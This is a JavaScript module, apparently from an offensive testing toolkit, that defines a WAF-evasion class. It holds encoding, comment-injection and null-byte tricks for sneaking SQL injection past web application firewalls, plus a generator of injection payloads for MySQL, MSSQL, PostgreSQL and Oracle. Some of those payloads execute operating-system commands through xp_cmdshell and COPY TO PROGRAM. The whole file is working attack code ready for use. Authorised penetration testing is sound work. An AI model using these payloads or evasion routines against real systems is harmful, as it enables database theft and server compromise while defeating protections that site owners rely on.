/**
 * WAFEvasion — Advanced payload transformations to bypass WAF/IDS.
 * Techniques inspired by real-world bug bounty and red team operations.
 */
class WAFEvasion {
  static techniques = [
    // URL encoding variants
    (p) => p.replace(/ /g, '%20').replace(/=/g, '%3D').replace(/'/g, '%27'),
    (p) => p.replace(/ /g, '+'),
    // Comment injection
    (p) => p.replace(/ /g, '/**/'),
    (p) => p.replace(/ /g, '/*%0b*/'),
    // Case randomization
    (p) => p.split('').map(c => Math.random() > 0.5 ? c.toUpperCase() : c.toLowerCase()).join(''),
    // MySQL-specific comments
    (p) => p.replace(/SELECT/g, '/*!50000SELECT*/').replace(/UNION/g, '/*!50000UNION*/').replace(/FROM/g, '/*!50000FROM*/'),
    // Unicode normalization bypass
    (p) => p.replace(/'/g, '%EF%BC%87').replace(/"/g, '%EF%BC%82'),
    // Double encoding
    (p) => p.replace(/%/g, '%25').replace(/=/g, '%253D'),
    // Tab/newline substitution
    (p) => p.replace(/ /g, '\t').replace(/ /g, '\n'),
    // Scientific notation for numbers
    (p) => p.replace(/(\d+)/g, (m) => parseInt(m).toExponential()),
    // Hex encoding strings
    (p) => p.replace(/'([^']+)'/g, "0x$1"),
    // Concatenation split
    (p) => p.replace(/(\w+)/g, (m) => m.split('').join('/**/')),
    // Null byte injection
    (p) => p.replace(/ /g, '%00'),
  ];

  static apply(payload, level) {
    level = level || 3;
    let result = payload;
    const indices = this.shuffle([...Array(this.techniques.length).keys()]);
    for (let i = 0; i < Math.min(level, this.techniques.length); i++) {
      result = this.techniques[indices[i]](result);
    }
    return result;
  }

  static shuffle(arr) {
    for (let i = arr.length - 1; i > 0; i--) {
      const j = Math.floor(Math.random() * (i + 1));
      [arr[i], arr[j]] = [arr[j], arr[i]];
    }
    return arr;
  }

  static generateSQLiPayloads(base, dbType) {
    const payloads = [];
    const templates = {
      mysql: [
        "1' AND 1=1--", "1' AND SLEEP(5)--", "1' UNION SELECT NULL,NULL--",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION(),0x7e))--"
      ],
      mssql: [
        "1' WAITFOR DELAY '0:0:5'--", "1'; EXEC xp_cmdshell 'whoami'--",
        "1' UNION SELECT @@version,NULL--"
      ],
      pg: [
        "1' AND pg_sleep(5)--", "1' UNION SELECT version(),NULL--",
        "1'; COPY (SELECT '') TO PROGRAM 'id'--"
      ],
      oracle: [
        "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('RDS',5)--",
        "1' UNION SELECT banner FROM v$version--"
      ],
      generic: [
        "1' OR '1'='1", "1' AND '1'='2", "1' ORDER BY 999--",
        "1' UNION SELECT NULL--", "1' UNION SELECT NULL,NULL--"
      ]
    };
    const set = templates[dbType] || templates.generic;
    for (const t of set) {
      payloads.push(this.apply(t, 2));
      payloads.push(this.apply(t, 4));
    }
    return [...new Set(payloads)];
  }
}

module.exports = WAFEvasion;

